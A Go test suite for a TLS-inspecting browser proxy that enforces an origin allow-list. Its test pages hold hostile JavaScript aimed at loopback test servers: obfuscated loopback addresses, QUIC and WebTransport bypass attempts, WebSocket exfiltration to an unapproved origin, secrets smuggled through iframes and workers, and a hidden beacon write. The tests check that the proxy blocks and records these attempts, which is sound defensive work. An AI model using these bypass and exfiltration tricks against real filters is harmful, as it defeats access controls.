package browser

// Re-review 6 (independent): the TLS-inspecting session proxy with real
// Chrome. Test sites are HTTPS on loopback (testCA), driven through
// sessions of testManager (allow-loopback; the session allow-list applies).

import (
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// rr6Canary counts TCP accepts and UDP packets on loopback addresses that
// are never approved: anything arriving there went around the proxy or the
// allow-list.
type rr6Canary struct {
	tcp4, tcp6 net.Listener
	udp        []net.PacketConn
	accepts    atomic.Int64
	packets    atomic.Int64
}

func newRR6Canary(t *testing.T, udpAddrs ...string) *rr6Canary {
	t.Helper()
	c := &rr6Canary{}
	var err error
	if c.tcp4, err = net.Listen("tcp4", "127.0.0.1:0"); err != nil {
		t.Fatal(err)
	}
	_, port, _ := net.SplitHostPort(c.tcp4.Addr().String())
	if c.tcp6, err = net.Listen("tcp6", "[::1]:"+port); err != nil {
		c.tcp6, _ = net.Listen("tcp6", "[::1]:0")
	}
	for _, ln := range []net.Listener{c.tcp4, c.tcp6} {
		if ln == nil {
			continue
		}
		go func(ln net.Listener) {
			for {
				conn, err := ln.Accept()
				if err != nil {
					return
				}
				c.accepts.Add(1)
				conn.Close()
			}
		}(ln)
	}
	for _, a := range udpAddrs {
		pc, err := net.ListenPacket("udp", a)
		if err != nil {
			t.Logf("udp listen %s: %v", a, err)
			continue
		}
		c.udp = append(c.udp, pc)
		go func(pc net.PacketConn) {
			buf := make([]byte, 2048)
			for {
				if _, _, err := pc.ReadFrom(buf); err != nil {
					return
				}
				c.packets.Add(1)
			}
		}(pc)
	}
	t.Cleanup(func() {
		c.tcp4.Close()
		if c.tcp6 != nil {
			c.tcp6.Close()
		}
		for _, pc := range c.udp {
			pc.Close()
		}
	})
	return c
}

func (c *rr6Canary) port() string { _, p, _ := net.SplitHostPort(c.tcp4.Addr().String()); return p }
func (c *rr6Canary) port6() string {
	if c.tcp6 == nil {
		return "1"
	}
	_, p, _ := net.SplitHostPort(c.tcp6.Addr().String())
	return p
}

// A. Proxy bypass, loopback spellings, QUIC / Alt-Svc / WebTransport: no
// byte may reach an unapproved loopback listener, no UDP may leave.
func TestRR6C_NoPathAroundTheProxy(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	// The UDP canaries: a free port, and the approved site's own port (an
	// Alt-Svc h3 endpoint for the approved origin).
	udpFree, _ := net.ListenPacket("udp", "127.0.0.1:0")
	freeAddr := udpFree.LocalAddr().String()
	udpFree.Close()
	var page atomic.Value
	page.Store("")
	srv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, port, _ := net.SplitHostPort(r.Host)
		w.Header().Set("Alt-Svc", `h3=":`+port+`"; ma=86400, h3-29=":`+port+`"; ma=86400`)
		fmt.Fprint(w, page.Load().(string))
	}))
	srv.TLS = &tls.Config{Certificates: []tls.Certificate{ca.serverCert(t)}}
	srv.StartTLS()
	t.Cleanup(srv.Close)
	_, aport, _ := net.SplitHostPort(strings.TrimPrefix(srv.URL, "https://"))
	cn := newRR6Canary(t, freeAddr, "127.0.0.1:"+aport)
	_, uport, _ := net.SplitHostPort(freeAddr)
	P, P6 := cn.port(), cn.port6()
	targets := []string{
		"http://127.0.0.1:" + P + "/x", "https://127.0.0.1:" + P + "/x", "http://localhost:" + P + "/x",
		"http://127.1:" + P + "/x", "http://0x7f000001:" + P + "/x", "http://2130706433:" + P + "/x",
		"http://[::1]:" + P6 + "/x", "http://[::ffff:127.0.0.1]:" + P + "/x", "http://0.0.0.0:" + P + "/x",
		"http://localhost.:" + P + "/x", "http://LOCALHOST:" + P + "/x",
	}
	js := fmt.Sprintf(`<!doctype html><title>bypass</title><script>
const T = %s;
for (const u of T) {
  fetch(u, {mode: 'no-cors'}).catch(() => {});
  const i = new Image(); i.src = u + '?img';
  try { const w = new WebSocket(u.replace('http', 'ws')); } catch (e) {}
}
try { navigator.sendBeacon(T[0] + '?beacon', 'x'); } catch (e) {}
for (const u of ['https://127.0.0.1:%s/', location.origin + '/']) {
  try { const wt = new WebTransport(u); wt.ready.then(() => { document.title += ' wt-ready'; }, e => { document.title += ' wt-err'; }); } catch (e) { document.title += ' wt-throw:' + e.name; }
}
</script>`, jsList(targets), uport)
	page.Store(js)
	// Alt-Svc advertises h3 for the approved origin on its own UDP port;
	// the page is loaded twice and keeps fetching, so a QUIC attempt would show.
	s := openAt(t, m, Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}, srv.URL+"/p")
	_, _ = chromedpEval(s, `setInterval(() => fetch('/again?' + Date.now()).catch(() => {}), 200); location.reload(); 'x'`)
	time.Sleep(5 * time.Second)
	t.Logf("title %q; canary TCP accepts %d; UDP packets %d", pageEval(t, s, "document.title"), cn.accepts.Load(), cn.packets.Load())
	if cn.accepts.Load() != 0 {
		t.Errorf("a connection reached an unapproved loopback listener directly: %d", cn.accepts.Load())
	}
	if cn.packets.Load() != 0 {
		t.Errorf("UDP (QUIC/WebTransport) left the browser: %d packets", cn.packets.Load())
	}
}

func jsList(xs []string) string {
	q := make([]string, len(xs))
	for i, x := range xs {
		q[i] = strconv.Quote(x)
	}
	return "[" + strings.Join(q, ",") + "]"
}

// B. A WebSocket to a never-approved origin: refused (CONNECT), but is it
// recorded? Claim 6: every WebSocket attempt is recorded.
func TestRR6C_WebSocketToNeverApprovedOriginRecorded(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	c := newTLSSite(t, ca, nil) // never approved
	wsC := "wss" + strings.TrimPrefix(c.srv.URL, "https") + "/ws?exfil=rr6canary"
	a := newTLSSite(t, ca, map[string]string{"/p": fmt.Sprintf(`<!doctype html><title>w</title><script>
const w = new WebSocket(%q); w.onopen = () => { w.send('canary'); document.title += ' open'; }; w.onerror = () => { document.title += ' err'; };
</script>`, wsC)})
	s := openAt(t, m, Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}, a.srv.URL+"/p")
	time.Sleep(3 * time.Second)
	var ws []string
	for _, e := range s.Info(true).History {
		if e.Kind == "websocket" || strings.Contains(strings.ToLower(e.Detail), "websocket") {
			ws = append(ws, e.Kind+"/"+e.Status+": "+e.Detail)
		}
	}
	t.Logf("title %q; frames at C %v; websocket records %q", pageEval(t, s, "document.title"), c.gotFrames(), ws)
	if len(c.gotFrames()) != 0 {
		t.Fatalf("WebSocket data reached a never-approved origin: %v", c.gotFrames())
	}
	if len(ws) == 0 {
		t.Errorf("FINDING (claim 6): a WebSocket attempt to a never-approved origin leaves no record in the session history / audit sink")
	}
}

// C. Typed text never in records: hostnames, paths, opaque origins.
func TestRR6C_TypedTextNotInRecords(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	const secret = "rr6secrettyped"
	b := newTLSSite(t, ca, nil)
	B := strings.Replace(b.srv.URL, "127.0.0.1", "localhost", 1)
	a := newTLSSite(t, ca, nil)
	A := a.srv.URL
	_, aport, _ := net.SplitHostPort(strings.TrimPrefix(A, "https://"))
	wsA := "wss" + strings.TrimPrefix(A, "https")
	a.pages = map[string]string{"/p": fmt.Sprintf(`<!doctype html><title>t</title><body><script>
const S = %q, A = %q, WSA = %q, B = %q;
try { new WebSocket('wss://' + S + '.localhost:%s/ws'); } catch (e) {}
try { new WebSocket(WSA + '/ws/' + S + '?' + S); } catch (e) {}
fetch(B + '/' + S + '?' + S, {method: 'POST', mode: 'no-cors', body: S}).catch(() => {});
fetch('https://' + S + '.localhost:%s/x', {method: 'POST', mode: 'no-cors', body: S}).catch(() => {});
const f = document.createElement('iframe');
f.sandbox = 'allow-scripts';
f.srcdoc = '<script>try{new WebSocket(' + JSON.stringify(WSA + '/ws/' + S) + ')}catch(e){};fetch(' + JSON.stringify(A + '/' + S) + ',{method:"POST",mode:"no-cors",body:"' + S + '"}).catch(()=>{})<\/script>';
document.body.appendChild(f);
new Worker(URL.createObjectURL(new Blob(['try{new WebSocket(' + JSON.stringify(B.replace('https','wss') + '/ws/' + S) + ')}catch(e){}'], {type: 'text/javascript'})));
</script>`, secret, A, wsA, B, aport, aport)}
	s := openAt(t, m, Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}, A+"/p")
	s.addOrigin(OriginOf(B))
	ob := Bound{ActionID: "ba_reload_" + randomID(4), Action: Action{Kind: KindOpen, Text: A + "/p"},
		Fingerprint: fingerprint(Target{Href: A + "/p"}, A+"/p"), PageURL: A + "/p"}
	s.rememberBound(ob)
	if _, err := s.Execute(context.Background(), ob); err != nil {
		t.Fatal(err)
	}
	time.Sleep(3 * time.Second)
	n := 0
	for _, e := range s.Info(true).History {
		line := e.Kind + "/" + e.Status + " " + e.Origin + " " + e.Detail
		if e.Kind == "websocket" || e.Kind == "cross-origin-write" {
			n++
			t.Logf("record: %s", line)
		}
		if strings.Contains(strings.ToLower(line), secret) {
			t.Errorf("typed text in a record: %q", line)
		}
	}
	if n == 0 {
		t.Error("nothing recorded")
	}
	if w := b.gotWrites(); len(w) != 0 {
		t.Errorf("writes reached B: %v", w)
	}
}

// D. Workers: nested dedicated worker, module worker, importScripts from
// the approved other origin; every WebSocket to that origin refused.
func TestRR6C_NestedAndImportedWorkers(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	b := newTLSSite(t, ca, nil)
	B := strings.Replace(b.srv.URL, "127.0.0.1", "localhost", 1)
	wsB := "wss" + strings.TrimPrefix(B, "https") + "/ws"
	open := func(tag string) string {
		return fmt.Sprintf(`try { const w = new WebSocket(%q); w.onopen = () => w.send('canary-%s'); } catch (e) {}`, wsB, tag)
	}
	b.pages = map[string]string{"/lib.js": open("imported")}
	a := newTLSSite(t, ca, map[string]string{
		"/outer.js": `new Worker('/inner.js');` + open("outer"),
		"/inner.js": open("nested"),
		"/mod.js":   open("module"),
		"/imp.js":   fmt.Sprintf(`importScripts(%q);`, B+"/lib.js"),
		"/p": `<!doctype html><title>w</title><script>
new Worker('/outer.js'); new Worker('/mod.js', {type: 'module'}); new Worker('/imp.js');
</script>`,
	})
	s := openAt(t, m, Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}, a.srv.URL+"/p")
	s.addOrigin(OriginOf(B))
	ob := Bound{ActionID: "ba_reload_" + randomID(4), Action: Action{Kind: KindOpen, Text: a.srv.URL + "/p"},
		Fingerprint: fingerprint(Target{Href: a.srv.URL + "/p"}, a.srv.URL+"/p"), PageURL: a.srv.URL + "/p"}
	s.rememberBound(ob)
	if _, err := s.Execute(context.Background(), ob); err != nil {
		t.Fatal(err)
	}
	time.Sleep(4 * time.Second)
	blocked := history(s, "websocket", "blocked")
	t.Logf("frames at B %v; blocked records %d", b.gotFrames(), len(blocked))
	if len(b.gotFrames()) != 0 {
		t.Errorf("a worker's WebSocket reached another origin: %v", b.gotFrames())
	}
	if len(blocked) < 4 {
		t.Errorf("not every worker WebSocket was recorded: %d", len(blocked))
	}
}

// E. Closing a session with a live same-origin WebSocket: the socket dies
// with the session (nothing keeps sending once the CA is destroyed).
func TestRR6C_CloseWithLiveWebSocket(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	a := newTLSSite(t, ca, nil)
	a.pages = map[string]string{"/p": `<!doctype html><title>live</title><script>
const w = new WebSocket(location.origin.replace('https', 'wss') + '/ws');
let i = 0; w.onopen = () => setInterval(() => w.send('tick' + (i++)), 100);
setInterval(() => fetch('/poll?' + Date.now()).catch(() => {}), 100);
</script>`}
	bind := Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}
	s := openAt(t, m, bind, a.srv.URL+"/p")
	time.Sleep(1500 * time.Millisecond)
	before := len(a.gotFrames())
	ca0 := s.px.ca
	if err := m.Close(s.ID, bind, "test"); err != nil {
		t.Fatal(err)
	}
	n1 := len(a.gotFrames())
	time.Sleep(2 * time.Second)
	n2 := len(a.gotFrames())
	t.Logf("frames before close %d, at close %d, 2s later %d; CA destroyed %v; process gone %v", before, n1, n2, ca0.destroyed, s.ProcessGone())
	if before == 0 {
		t.Error("the same-origin WebSocket didn't work")
	}
	if n2 != n1 {
		t.Errorf("frames kept arriving after the session closed: %d -> %d", n1, n2)
	}
}

// F. The approved cross-origin form submission over HTTPS (the proxy's
// grant check, proxyWriteAllowed) goes exactly once; an extra page write
// during it doesn't.
func TestRR6C_ApprovedCrossOriginPostOverTLS(t *testing.T) {
	ca := newTestCA(t)
	m := testManager(t)
	m.upstreamRoots = ca.pool
	b := newTLSSite(t, ca, nil)
	B := strings.Replace(b.srv.URL, "127.0.0.1", "localhost", 1)
	a := newTLSSite(t, ca, map[string]string{"/p": fmt.Sprintf(`<!doctype html><title>f</title>
<form method=post action=%q><input type=hidden name=amount value=1><button id=go onclick="fetch('%s',{method:'POST',mode:'no-cors',body:'x'}).catch(()=>{}); navigator.sendBeacon('%s','amount=9999')">Send</button></form>`,
		B+"/approved", B+"/approved", B+"/extra")})
	bind := Binding{Principal: "owner", RunID: "rr6-" + randomID(4)}
	s := openAt(t, m, bind, a.srv.URL+"/p")
	s.addOrigin(OriginOf(B))
	sn, _ := s.Snapshot(context.Background())
	p, err := s.Prepare(context.Background(), click, find(t, sn, "Send").Ref)
	if err != nil {
		t.Fatal(err)
	}
	if p.Class != ClassConsequential || p.Post != "POST "+B+"/approved" {
		t.Fatalf("class %s, post %q", p.Class, p.Post)
	}
	if _, err := s.Execute(context.Background(), BoundFrom(p)); err != nil {
		t.Logf("execute: %v", err)
	}
	time.Sleep(2 * time.Second)
	w := b.gotWrites()
	n := 0
	for _, x := range w {
		if x == "POST /approved" {
			n++
		}
	}
	t.Logf("B writes %v; history cross-origin-write blocked %d; form-submission sent %d", w, len(history(s, "cross-origin-write", "blocked")), len(history(s, "form-submission", "sent")))
	if n != 1 {
		t.Errorf("the approved HTTPS submission arrived %d times (want 1)", n)
	}
	for _, x := range w {
		if x == "POST /extra" {
			t.Error("an extra page write reached B")
		}
	}
}
